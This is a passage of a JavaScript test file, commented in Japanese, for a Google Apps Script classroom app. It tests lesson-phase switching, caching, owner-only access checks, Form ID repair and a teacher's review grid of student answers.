  // 厳格 ACL の経路 (preloaded user なし) は児童には Access denied = 空 config を返す
  h.context.getConfigOrDefault = (uid, user) => {
    calls.push({ uid, hasUser: Boolean(user) });
    return user ? { activeLessonId: lessonId } : {};
  };
  h.context.findPublishedBoardOwner_ = (uid, viewerEmail) => {
    calls.push({ published: uid, viewerEmail });
    return { userId: uid, userEmail: 'teacher@example.com' };
  };
  h.setEmail('student@example.com');
  const info = h.context.__getViewerLessonPhase_('u1');
  assert.ok(info, '児童にも現在フェーズが返る');
  assert.equal(info.screenRole, 'input');
  assert.deepEqual(calls[0], { published: 'u1', viewerEmail: 'student@example.com' });
  assert.equal(calls[1].hasUser, true, '所有者レコードを preloaded で渡し、厳格 ACL を通らない');
});

test('__getViewerLessonPhase_: 非公開ボードは児童に授業情報を返さない', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = () => ({ activeLessonId: lessonId });
  h.context.findPublishedBoardOwner_ = () => null;
  h.setEmail('student@example.com');
  assert.equal(h.context.__getViewerLessonPhase_('u1'), null);
});

test('__getViewerLessonPhase_: 児童の polling は cache から返し、教師がフェーズを進めると invalidate される', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const store = new Map();
  const ops = [];
  h.context.CacheService = {
    getScriptCache: () => ({
      get: (k) => { ops.push('get:' + k); return store.has(k) ? store.get(k) : null; },
      put: (k, v) => { ops.push('put:' + k); store.set(k, v); },
      remove: (k) => { ops.push('remove:' + k); store.delete(k); }
    })
  };
  h.context.saveToCacheWithSizeCheck_ = (k, v, ttl) => {
    if (!k.endsWith(':last')) assert.equal(ttl, 10, '短期 TTL');
    h.context.CacheService.getScriptCache().put(k, JSON.stringify(v));
    return true;
  };
  const rowReads = { n: 0 };
  const origGetRange = h.lessonsSheet.getRange;
  h.lessonsSheet.getRange = function () { rowReads.n++; return origGetRange.apply(this, arguments); };

  const first = h.context.__getViewerLessonPhase_('u1');
  assert.equal(first.screenRole, 'input');
  const readsAfterFirst = rowReads.n;
  const second = h.context.__getViewerLessonPhase_('u1');
  assert.deepEqual(second, first);
  assert.equal(rowReads.n, readsAfterFirst, '2 回目は lessons シートを読まない');

  // 教師が進める → cache が消え、次の polling で新フェーズ
  const adv = h.context.advanceLessonPhase('u1', lessonId, 'next');
  assert.equal(adv.success, true, adv.message);
  assert.ok(ops.some(o => o === 'remove:lesson_phase_v2_u1'), 'advance が invalidate する');
  assert.equal(h.context.__getViewerLessonPhase_('u1').screenRole, 'browse');
});

// 授業を「終える」と、ボードは公開のまま同じシートを指す。null (授業中でない) のままだと学級の
//   絞り込みが外れ、まだその授業をしていない学級の児童に前の学級の回答が見えた (2026-10-30 の不具合)。
test('__getViewerLessonPhase_: 終えた授業のシートにつながったままなら、印を立てる (cache からも)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const ended = h.context.endLesson('u1', lessonId);
  assert.equal(ended.success, true, ended.message);
  const lesson = h.context.__findLessonById_(lessonId).lesson;
  assert.equal(lesson.state, 'completed');
  const sheetName = lesson.lessonJson.phases[0].sheetName;
  assert.ok(sheetName, 'フェーズにシート名がある');
  h.context.getConfigOrDefault = () => ({ activeLessonId: lessonId, sheetName });
  const store = new Map();
  h.context.CacheService = { getScriptCache: () => ({
    get: (k) => store.get(k) || null, put: (k, v) => store.set(k, v), remove: (k) => store.delete(k) }) };
  h.context.saveToCacheWithSizeCheck_ = (k, v) => { store.set(k, JSON.stringify(v)); return true; };

  assert.equal(h.context.__getViewerLessonPhase_('u1'), null, 'フェーズは授業中でないのと同じ (児童の画面は授業から外れる)');
  assert.equal(h.context.__viewerOnEndedLesson_('u1'), true);
  // 2 回目は cache から。印も cache から戻る。
  h.context.getConfigOrDefault = () => { throw new Error('cache から返すはず'); };
  assert.equal(h.context.__getViewerLessonPhase_('u1'), null);
  assert.equal(h.context.__viewerOnEndedLesson_('u1'), true, 'cache から返しても印が立つ');
});

test('__getViewerLessonPhase_: 終えた授業でも、ボードを別のシートに戻したら印を立てない (掲示板を壊さない)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  assert.equal(h.context.endLesson('u1', lessonId).success, true);
  h.context.getConfigOrDefault = () => ({ activeLessonId: lessonId, sheetName: 'フォームの回答 1' });
  assert.equal(h.context.__getViewerLessonPhase_('u1', { fresh: true }), null);
  assert.equal(h.context.__viewerOnEndedLesson_('u1'), false);
});

test('__getViewerLessonPhase_: 授業中 (active) には終えた印を立てない', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  const sheetName = h.context.__findLessonById_(lessonId).lesson.lessonJson.phases[0].sheetName;
  h.context.getConfigOrDefault = () => ({ activeLessonId: lessonId, sheetName });
  assert.equal(h.context.__getViewerLessonPhase_('u1', { fresh: true }).screenRole, 'input');
  assert.equal(h.context.__viewerOnEndedLesson_('u1'), false);
});

test('__getViewerLessonPhase_: fresh 指定は cache を読まない (投稿の権能検証用)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const store = new Map([['lesson_phase_v2_u1', JSON.stringify({ phase: { lessonId, phaseIndex: 4, screenRole: 'reflect' } })]]);
  h.context.CacheService = { getScriptCache: () => ({ get: (k) => store.get(k) || null, put: () => {}, remove: () => {} }) };
  assert.equal(h.context.__getViewerLessonPhase_('u1').screenRole, 'reflect', '通常は cache を返す');
  assert.equal(h.context.__getViewerLessonPhase_('u1', { fresh: true }).screenRole, 'input', 'fresh は実体を読む');
});

test('__getViewerLessonPhase_: 児童がクラスを選べるよう、授業のクラス一覧を返す', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const info = h.context.__getViewerLessonPhase_('u1');
  assert.deepEqual(Array.from(info.classes), ['6年1組']);
});

test('advanceLessonPhase: 同じフェーズへの切替は config を再適用して成功する (切替失敗からの自己修復)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  const patches = [];
  h.context.applyConfigPatch_ = (uid, patch) => { patches.push(patch); return { success: true }; };
  const res = h.context.advanceLessonPhase('u1', lessonId, null, 0);
  assert.equal(res.success, true, res.message);
  assert.equal(res.data.activePhaseIndex, 0);
  assert.equal(res.data.reapplied, true);
  assert.equal(patches.length, 1);
  assert.equal(patches[0].sheetName, 'phase1', '現在フェーズの設定が書き直される');
  // 遷移は増えない (同じフェーズなので)
  const after = h.context.__findLessonById_(lessonId).lesson.lessonJson.profileTransitions;
  assert.equal(after.length, 1);
});

test('advanceLessonPhase: config patch が落ちても授業は進んでおり、再適用の案内を返す', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.applyConfigPatch_ = () => ({ success: false, message: 'users シートを読み取れませんでした' });
  const res = h.context.advanceLessonPhase('u1', lessonId, 'next');
  assert.equal(res.success, false);
  assert.equal(res.error, 'PHASE_CONFIG_PATCH_FAILED');
  assert.equal(res.activePhaseIndex, 1);
  assert.match(res.message, /もう一度/);
  assert.equal(h.context.__activePhaseIndex_(h.context.__findLessonById_(lessonId).lesson.lessonJson), 1);
});

test('advanceLessonPhase: ボードの設定が別の保存と重なった (etag_mismatch) ら、読み直して 1 回だけかけ直す', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  const orig = h.context.applyConfigPatch_;
  let calls = 0, cleared = 0;
  h.context.clearDatabaseUserCache_ = () => { cleared++; };
  h.context.applyConfigPatch_ = (...args) => {
    calls++;
    if (calls === 1) return { success: false, error: 'etag_mismatch', message: 'Configuration has been modified by another user' };
    return orig(...args);
  };
  const res = h.context.advanceLessonPhase('u1', lessonId, 'next');
  assert.equal(res.success, true, res.message);
  assert.equal(calls, 2);
  assert.equal(cleared, 1, 'users の cache を古くしてから読み直す');
});

test('advanceLessonPhase: 重なった相手が後の切替で別のフェーズへ進んでいたら、かけ直さない (後の設定を上書きしない)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  let calls = 0;
  h.context.applyConfigPatch_ = () => {
    calls++;
    // 書き込みの間に、別の端末の切替が授業を 2 へ進めた
    const found = h.context.__findLessonById_(lessonId).lesson;
    const lj = JSON.parse(JSON.stringify(found.lessonJson));
    lj.profileTransitions.push({ ts: new Date().toISOString(), from: 1, to: 2 });
    h.context.__updateLessonRow_(lessonId, { lessonJson: lj });
    return { success: false, error: 'etag_mismatch', message: 'Configuration has been modified by another user' };
  };
  const res = h.context.advanceLessonPhase('u1', lessonId, 'next');
  assert.equal(calls, 1, 'かけ直していない');
  assert.equal(res.success, true);
  assert.equal(res.data.superseded, true);
  assert.equal(res.data.activePhaseIndex, 2);
});

test('purgeLessonData_: 終わった授業を、回答シートのタブ・記録の行・授業の行ごと消す (確かめつき)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: 'r' });
  h.context.getPublishedSheetData = () => ({ success: true, data: [{ rowIndex: 2, class: '6年1組', answer: 4, reason: 'r', numericX: 4, numericY: 2 }] });
  advanceAsTeacher(h, lessonId, 1);   // 記録が lesson_responses に入る
  h.responsesSheet._data.push(['other_lesson', 0, 2, '', '', '', 'ほかの授業', 1, 1]);
  const name = h.context.__findLessonById_(lessonId).lesson.name;
  h.setEmail('teacher@example.com');
  assert.match(h.context.purgeLessonData_('u1', lessonId, name).message, /実行中/);
  h.context.endLesson('u1', lessonId);
  h.context.__boardLessonId_ = () => '';
  assert.match(h.context.purgeLessonData_('u1', lessonId, 'ちがう名前').message, /一致しません/);

  const before = h.nativeSheets.size;
  const dry = h.context.purgeLessonData_('u1', lessonId, name, { dryRun: true });
  assert.equal(dry.success, true, dry.message);
  assert.equal(h.nativeSheets.size, before, 'dryRun は消さない');
  assert.ok(dry.data.archiveRows >= 1);

  const res = h.context.purgeLessonData_('u1', lessonId, name);
  assert.equal(res.success, true, res.message);
  assert.equal(h.nativeSheets.size, 0, '回答シートのタブが消える');
  const left = h.responsesSheet._data.slice(1).map((r) => r[0]);
  assert.deepEqual(left, ['other_lesson'], 'ほかの授業の記録は残る');
  assert.equal(h.context.__findLessonById_(lessonId).notFound, true, '授業の行も消える');
});

test('updateLessonDraft: 授業モードの classes は実行中でも直せて、児童の選択肢に届く', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  const res = h.context.updateLessonDraft('u1', lessonId, 'classes', ['6年1組', '6年2組', '6年3組', '6年4組']);
  assert.equal(res.success, true, res.message);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  assert.deepEqual(Array.from(h.context.__getViewerLessonPhase_('u1').classes), ['6年1組', '6年2組', '6年3組', '6年4組']);
  // classes 以外は従来どおり draft のみ
  const other = h.context.updateLessonDraft('u1', lessonId, 'name', '別名');
  assert.equal(other.success, false);
  assert.match(other.message, /draft/);
});

test('updateLessonDraft: 授業モードの問いの文は実行中でも直せて、児童画面に届く (他の項目は draft のみ)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  const q = '自由に言葉を送り合えるからこそ、あなたが大切にしたいことは何だろう。';
  const res = h.context.updateLessonDraft('u1', lessonId, 'phases.0.question', q);
  assert.equal(res.success, true, res.message);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  assert.equal(h.context.__getViewerLessonPhase_('u1').question, q);
  // bracket 表記も同じ扱い
  assert.equal(h.context.updateLessonDraft('u1', lessonId, 'phases[0].question', q + '？').success, true);
  // 問い以外のフェーズ設定 (座標系・画面の役割) は実行中に変えない
  for (const path of ['phases.0.formTemplate', 'phases.0.screenRole', 'phases.0.question.extra', 'phases']) {
    const r = h.context.updateLessonDraft('u1', lessonId, path, 'x');
    assert.equal(r.success, false, path);
    assert.match(r.message, /draft/);
  }
});

test('数直線の授業モード: 最初の入力フェーズの形式が全フェーズに揃い、児童は横の値だけで送れる', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ (数直線)', 'dialogue-2phase');
  const lessonId = draft.data.lesson.lessonId;
  h.context.updateLessonDraft('u1', lessonId, 'classes', ['6年1組']);
  h.context.updateLessonDraft('u1', lessonId, 'phases.0.formTemplate', 'numberline');
  h.context.updateLessonDraft('u1', lessonId, 'phases.0.templateOptions', { lowLabel: '自首を勧める', highLabel: '逃がす' });
  const patches = [];
  h.context.applyConfigPatch_ = (uid, patch) => { patches.push(patch); return { success: true }; };
  const started = h.context.startLesson('u1', lessonId);
  assert.equal(started.success, true, started.message);
  const phases = Array.from(started.data.lesson.lessonJson.phases);
  assert.deepEqual(phases.map(p => p.formTemplate), ['numberline', 'numberline'], '座標系は授業を通して 1 つ');
  assert.equal(patches[0].displaySettings.boardMode, 'numberline');
  assert.deepEqual(Object.assign({}, patches[0].xAxisLabels), { min: '自首を勧める', max: '逃がす' });
  assert.equal(patches[0].columnMapping.numericY, undefined, '数直線に縦の列は無い');

  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const info = h.context.__getViewerLessonPhase_('u1');
  assert.equal(info.formTemplate, 'numberline');
  h.setEmail('student@example.com');
  const res = h.context.submitLessonAnswer('u1', { lessonId, phaseIndex: 0, numericX: 4, reason: '理由', class: '6年1組', name: 'A' });
  assert.equal(res.success, true, res.message);
});

test('lessons シートの読みは 1 回 (getDataRange) で、行ごとの getRange を使わない', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  const counts = { dataRange: 0, range: 0 };
  const origDR = h.lessonsSheet.getDataRange, origR = h.lessonsSheet.getRange;
  h.lessonsSheet.getDataRange = function () { counts.dataRange++; return origDR.apply(this, arguments); };
  h.lessonsSheet.getRange = function () { counts.range++; return origR.apply(this, arguments); };
  const found = h.context.__findLessonById_(lessonId);
  assert.ok(found && found.lesson.lessonId === lessonId);
  assert.equal(found.rowIndex, 2);
  assert.equal(counts.dataRange, 1);
  assert.equal(counts.range, 0, '該当行の個別読みをしない');
  const list = h.context.listLessons('u1');
  assert.equal(list.data.lessons.length, 1);
  assert.equal(counts.dataRange, 2);
  assert.equal(counts.range, 0);
});

test('回答シートの読み (航跡) は cache され、送信 (board version の bump) で次の読みが新しくなる', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const store = new Map();
  h.context.CacheService = { getScriptCache: () => ({
    get: (k) => store.has(k) ? store.get(k) : null, put: (k, v) => store.set(k, v), remove: (k) => store.delete(k)
  }) };
  h.context.saveToCacheWithSizeCheck_ = (k, v, ttl) => {
    if (k.startsWith('lesson_rows_')) assert.equal(ttl, 60);
    store.set(k, JSON.stringify(v)); return true;
  };
  h.setEmail('student@example.com');
  assert.equal(h.context.submitLessonAnswer('u1', { lessonId, phaseIndex: 0, numericX: 2, numericY: 4, reason: 'r', class: '6年1組', name: 'A' }).success, true);
  const first = h.context.getMyLessonTrajectory('u1');
  assert.equal(first.data.phases.length, 1);
  const keysBefore = [...store.keys()].filter(k => k.startsWith('lesson_rows_'));
  assert.equal(keysBefore.length, 1, '全行が cache に入る');
  // 送信は board version を上げる = 書いた側が cache を捨てなくても、次の読みは別の key になる
  assert.equal(h.context.submitLessonAnswer('u1', { lessonId, phaseIndex: 0, numericX: 5, numericY: 1, reason: 'r2', class: '6年1組', name: 'A' }).success, true);
  const second = h.context.getMyLessonTrajectory('u1');
  assert.equal(second.data.phases[0].numericX, 5);
  assert.ok([...store.keys()].some(k => k.startsWith('lesson_rows_') && !keysBefore.includes(k)), '新しい version の key で読み直す');
});

test('授業モードの snapshot は入力フェーズだけ (出会う / 議論する では同じ行を重複して積まない)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getPublishedSheetData = () => ({ success: true, data: [{ rowIndex: 2, class: '6年1組', answer: 3, reason: 'r', numericX: 3, numericY: 4 }] });
  h.context.advanceLessonPhase('u1', lessonId, 'next');   // 考える → 出会う (考えるを capture)
  h.context.advanceLessonPhase('u1', lessonId, 'next');   // 出会う → 議論する (考えるを取り直す。同じ番号なので置き換え)
  h.context.advanceLessonPhase('u1', lessonId, 'next');   // 議論する → もう一度考える (capture しない)
  const snaps = h.context.__findLessonById_(lessonId).lesson.lessonJson.snapshots || [];
  assert.deepEqual(Array.from(snaps.map(s => s.phaseIndex)), [0]);
});

test('出会うから進むときに考えるの記録を取り直す (出会うで遅れて送った考えも記録に入る)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  const row = (i) => ({ rowIndex: i + 1, class: '6年1組', answer: 3, reason: 'r' + i, numericX: 3, numericY: 4 });
  let rows = [row(1)];
  h.context.getPublishedSheetData = () => ({ success: true, data: rows.slice() });
  h.context.advanceLessonPhase('u1', lessonId, 'next');   // 考える → 出会う (1 人分)
  rows = [row(1), row(2)];                                // 出会うの間に 2 人目が送った
  h.context.advanceLessonPhase('u1', lessonId, 'next');   // 出会う → 議論する (考えるを取り直す)
  const snaps = h.context.__findLessonById_(lessonId).lesson.lessonJson.snapshots || [];
  assert.deepEqual(Array.from(snaps.map(s => s.phaseIndex)), [0], '考えるの記録は 1 つのまま (置き換え)');
  assert.equal(snaps[0].rowCount, 2);
});

test('__getViewerLessonPhase_: フェーズを進めると screenRole が変わる', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  advanceAsTeacher(h, lessonId, 2);
  assert.equal(h.context.__getViewerLessonPhase_('u1').screenRole, 'discuss');
  advanceAsTeacher(h, lessonId, 4);
  assert.equal(h.context.__getViewerLessonPhase_('u1').screenRole, 'reflect');
});

test('__getViewerLessonPhase_: Form 経由の授業では null (掲示板モードは無関係)', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', '通常', 'doutoku-3phase');
  const lessonId = draft.data.lesson.lessonId;
  h.context.updateLessonDraft('u1', lessonId, 'classes', ['6年1組']);
  h.context.startLesson('u1', lessonId);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  assert.equal(h.context.__getViewerLessonPhase_('u1'), null);
});

test('__getViewerLessonPhase_: 授業をしていなければ null', () => {
  const h = loadContext();
  h.context.getConfigOrDefault = () => ({});
  assert.equal(h.context.__getViewerLessonPhase_('u1'), null);
});

// =====================================================================
// 航跡 (getMyLessonTrajectory)
// =====================================================================

test('getMyLessonTrajectory: 入力フェーズだけが航跡の点になる', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: '友達だから助けたい' });
  advanceAsTeacher(h, lessonId, 3);
  submitAs(h, 'child1@example.com', {
    lessonId, phaseIndex: 3, numericX: 4, numericY: 4,
    reason: 'やっぱり逃がす', addedInsight: '友情には厳しさも含まれる'
  });

  h.setEmail('child1@example.com');
  const res = h.context.getMyLessonTrajectory('u1');
  assert.equal(res.success, true);
  const phases = Array.from(res.data.phases);
  // browse / discuss は投稿が存在しないので点にならない
  assert.deepEqual(phases.map(p => p.phaseIndex), [0, 3]);
  assert.equal(phases[0].numericX, 4);
  assert.equal(phases[0].numericY, 2);
  assert.equal(phases[1].numericY, 4);
  assert.equal(phases[1].addedInsight, '友情には厳しさも含まれる');
});

test('getMyLessonTrajectory: 位置が変わらなくても記述の変化は残る', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: '友達だから' });
  advanceAsTeacher(h, lessonId, 3);
  submitAs(h, 'child1@example.com', {
    lessonId, phaseIndex: 3, numericX: 4, numericY: 2,
    reason: 'やっぱり逃がす。でもロレンゾのこれからを考えて決めたい',
    addedInsight: '友情には厳しさも含まれる'
  });

  h.setEmail('child1@example.com');
  const phases = Array.from(h.context.getMyLessonTrajectory('u1').data.phases);
  assert.equal(phases[0].numericX, phases[1].numericX);
  assert.equal(phases[0].numericY, phases[1].numericY);
  assert.notEqual(phases[0].reason, phases[1].reason);
  assert.ok(phases[1].addedInsight);
});

test('getMyLessonTrajectory: 他人の航跡は返らない (自分の分だけ)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 1, numericY: 1, reason: 'A' });
  submitAs(h, 'child2@example.com', { lessonId, phaseIndex: 0, numericX: 5, numericY: 5, reason: 'B' });

  h.setEmail('child2@example.com');
  const phases = Array.from(h.context.getMyLessonTrajectory('u1').data.phases);
  assert.equal(phases.length, 1);
  assert.equal(phases[0].numericX, 5);
  assert.equal(phases[0].reason, 'B');
});

// =====================================================================
// 移行由来の授業の Form 復旧 (closeLessonForms)
//
// profiles から移行した授業は formId に公開 URL 側の ID が入っており、
// FormApp.openById が通らない = フェーズごとの Form 開閉が効いていなかった。
// 回答スプレッドシートが編集用 URL を知っているので、そこから復旧する。
// =====================================================================

// 公開 ID では開けず、編集用 URL 経由でのみ開ける Form を再現する harness。
function loadFormRepairContext() {
  const h = loadContext();
  const opened = [];
  const acceptingCalls = [];
  const form = {
    getId: () => 'EDIT_ID_1',
    setAcceptingResponses: (b) => { acceptingCalls.push(b); }
  };
  h.context.FormApp = {
    openById: (id) => {
      opened.push(['byId', id]);
      if (id !== 'EDIT_ID_1') throw new Error('指定した ID のアイテムは見つかりませんでした');
      return form;
    },
    openByUrl: (url) => {
      opened.push(['byUrl', url]);
      if (url !== 'https://docs.google.com/forms/d/EDIT_ID_1/edit') throw new Error('not found');
      return form;
    }
  };
  // 回答 SS だけを差し替え、それ以外 (native の回答シート等) は元の挙動に委ねる。
  const originalOpenById = h.context.SpreadsheetApp.openById;
  h.context.SpreadsheetApp = Object.assign({}, h.context.SpreadsheetApp, {
    openById: (id) => {
      if (id === 'resp_ss_1') {
        return { getFormUrl: () => 'https://docs.google.com/forms/d/EDIT_ID_1/edit' };
      }
      if (id === 'missing_ss') return { getFormUrl: () => null };
      return originalOpenById(id);
    }
  });
  return { h, opened, acceptingCalls };
}

test('closeLessonForms: 公開 ID しか無くても回答シート経由で Form を締め切る', () => {
  const { h, acceptingCalls } = loadFormRepairContext();
  const draft = h.context.createLessonDraft('u1', '移行授業', 'doutoku-3phase');
  const lessonId = draft.data.lesson.lessonId;
  // 移行由来を再現: formId は公開 URL 側の ID、回答 SS はある
  const row = h.lessonsSheet._data[1];
  const j = JSON.parse(row[10]);
  j.phases = [{ name: '導入', formTemplate: 'numberline', formId: '1FAIpQLS_public', spreadsheetId: 'resp_ss_1', sheetName: 'フォームの回答 1' }];
  row[10] = JSON.stringify(j);

  const res = h.context.closeLessonForms('u1', lessonId);
  assert.equal(res.success, true, res.message);
  assert.equal(res.data.closed, 1);
  assert.equal(res.data.failed, 0);
  assert.equal(res.data.repaired, 1, '編集用 ID への復旧が記録されていない');
  assert.deepEqual(Array.from(acceptingCalls), [false]);
});

test('closeLessonForms: 復旧した編集用 ID を保存する (次回は 1 発で開く)', () => {
  const { h } = loadFormRepairContext();
  const draft = h.context.createLessonDraft('u1', '移行授業', 'doutoku-3phase');
  const lessonId = draft.data.lesson.lessonId;
  const row = h.lessonsSheet._data[1];
  const j = JSON.parse(row[10]);
  j.phases = [{ name: '導入', formTemplate: 'numberline', formId: '1FAIpQLS_public', spreadsheetId: 'resp_ss_1', sheetName: 'x' }];
  row[10] = JSON.stringify(j);

  h.context.closeLessonForms('u1', lessonId);
  const after = JSON.parse(h.lessonsSheet._data[1][10]);
  assert.equal(after.phases[0].formId, 'EDIT_ID_1');
});

test('closeLessonForms: 開けないフェーズは失敗として名前付きで報告する', () => {
  const { h } = loadFormRepairContext();
  const draft = h.context.createLessonDraft('u1', '移行授業', 'doutoku-3phase');
  const lessonId = draft.data.lesson.lessonId;
  const row = h.lessonsSheet._data[1];
  const j = JSON.parse(row[10]);
  j.phases = [{ name: '壊れたフェーズ', formTemplate: 'numberline', formId: '1FAIpQLS_public', spreadsheetId: 'missing_ss' }];
  row[10] = JSON.stringify(j);

  const res = h.context.closeLessonForms('u1', lessonId);
  assert.equal(res.data.failed, 1);
  assert.match(res.message, /壊れたフェーズ/);
});

test('closeLessonForms: 授業モード (native) は Form を使わないので no-op', () => {
  const { h } = loadFormRepairContext();
  const lessonId = startNativeLesson(h);
  const res = h.context.closeLessonForms('u1', lessonId);
  assert.equal(res.success, true);
  assert.equal(res.data.total, 0);
  assert.match(res.message, /使っていません/);
});

test('closeLessonForms: 所有者以外は実行できない', () => {
  const { h } = loadFormRepairContext();
  const draft = h.context.createLessonDraft('u1', '移行授業', 'doutoku-3phase');
  h.setEmail('someone@example.com');
  const res = h.context.closeLessonForms('u1', draft.data.lesson.lessonId);
  assert.equal(res.success, false);
});

// =====================================================================
// 教師の見取りグリッド (getLessonReviewGrid)
// =====================================================================

// 3 人の児童に、動かない子 / 大きく動く子 / 少し動く子 の航跡を作る。
function seedThreeStudents(h, lessonId) {
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  // phase 0 (考える)
  submitAs(h, 'stay@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: '友達だから助けたい', name: 'はるき' });
  submitAs(h, 'far@example.com', { lessonId, phaseIndex: 0, numericX: 5, numericY: 1, reason: '逃がす', name: 'みお' });
  submitAs(h, 'near@example.com', { lessonId, phaseIndex: 0, numericX: 2, numericY: 2, reason: '自首を勧める', name: 'そら' });
  // phase 3 (もう一度考える)
  advanceAsTeacher(h, lessonId, 3);
  submitAs(h, 'stay@example.com', {
    lessonId, phaseIndex: 3, numericX: 4, numericY: 2,
    reason: 'やっぱり逃がす。でもロレンゾのこれからを考えて決めたい',
    addedInsight: '友情には厳しさも含まれる', name: 'はるき'
  });
  submitAs(h, 'far@example.com', { lessonId, phaseIndex: 3, numericX: 1, numericY: 5, reason: '自首を勧める', name: 'みお' });
  submitAs(h, 'near@example.com', { lessonId, phaseIndex: 3, numericX: 3, numericY: 2, reason: 'すこし迷う', name: 'そら' });
  h.setEmail('teacher@example.com');
}

test('getLessonReviewGrid: 位置が動かなかった児童を先頭に並べる', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThreeStudents(h, lessonId);

  const res = h.context.getLessonReviewGrid('u1', lessonId);
  assert.equal(res.success, true, res.message);
  const students = Array.from(res.data.students);
  assert.deepEqual(students.map(s => s.name), ['はるき', 'そら', 'みお']);
  // 動かなかった児童は distance 0 かつ moved=false
  assert.equal(students[0].distance, 0);
  assert.equal(students[0].moved, false);
  assert.equal(students[2].moved, true);
});

test('getLessonReviewGrid: 位置不変でも理由の変化と加わったことが読める', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThreeStudents(h, lessonId);

  const students = Array.from(h.context.getLessonReviewGrid('u1', lessonId).data.students);
  const stay = students.find(s => s.name === 'はるき');
  assert.equal(stay.first.numericX, stay.last.numericX);
  assert.equal(stay.first.numericY, stay.last.numericY);
  assert.notEqual(stay.first.reason, stay.last.reason);
  assert.equal(stay.last.addedInsight, '友情には厳しさも含まれる');
});

test('getLessonReviewGrid: 1 フェーズしか答えていない児童は last が null で最後に並ぶ', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  submitAs(h, 'both@example.com', { lessonId, phaseIndex: 0, numericX: 3, numericY: 3, reason: 'A', name: 'ふたつ' });
  submitAs(h, 'once@example.com', { lessonId, phaseIndex: 0, numericX: 1, numericY: 1, reason: 'B', name: 'ひとつ' });
  advanceAsTeacher(h, lessonId, 3);
  submitAs(h, 'both@example.com', { lessonId, phaseIndex: 3, numericX: 5, numericY: 5, reason: 'C', name: 'ふたつ' });
  h.setEmail('teacher@example.com');

  const students = Array.from(h.context.getLessonReviewGrid('u1', lessonId).data.students);
  assert.equal(students[students.length - 1].name, 'ひとつ');
  assert.equal(students[students.length - 1].last, null);
  assert.equal(students[students.length - 1].answeredPhases, 1);
});

// 授業が終わると、どの config も回答シートを指さなくなり openSpreadsheet は拒否 (null) を返す。
//   以前はこれで見取りグリッドが黙って空になっていた (2026-10-10 本番で確認)。
test('getLessonReviewGrid: 授業後に通常の検証で開けなくても、所有者は回答を読める', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThreeStudents(h, lessonId);
  h.context.openSpreadsheet = () => null;

  const res = h.context.getLessonReviewGrid('u1', lessonId);
  assert.equal(res.success, true, res.message);
  assert.equal(res.data.students.length, 3);
});

test('getLessonReviewGrid: 授業後でも管理者 (先生として実行) はシートを直接開いて読める', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThreeStudents(h, lessonId);
  h.context.openSpreadsheet = () => null;   // どのボードの設定もこのシートを指していない
  h.setEmail('admin@example.com');

  const res = h.context.getLessonReviewGrid('u1', lessonId);
  assert.equal(res.success, true, res.message);
  assert.equal(res.data.students.length, 3);
});

test('授業中の回答一覧は授業後の経路を使わない (開けなければ空のまま)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThreeStudents(h, lessonId);
  h.context.openSpreadsheet = () => null;
  let fallbackUsed = false;
  h.context.SpreadsheetApp.openById = () => { fallbackUsed = true; return null; };

  h.context.getLessonLiveAnswers('u1', lessonId, {});
  assert.equal(fallbackUsed, false);
});

test('getLessonReviewGrid: 所有者以外は取得できない', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.setEmail('someone@example.com');
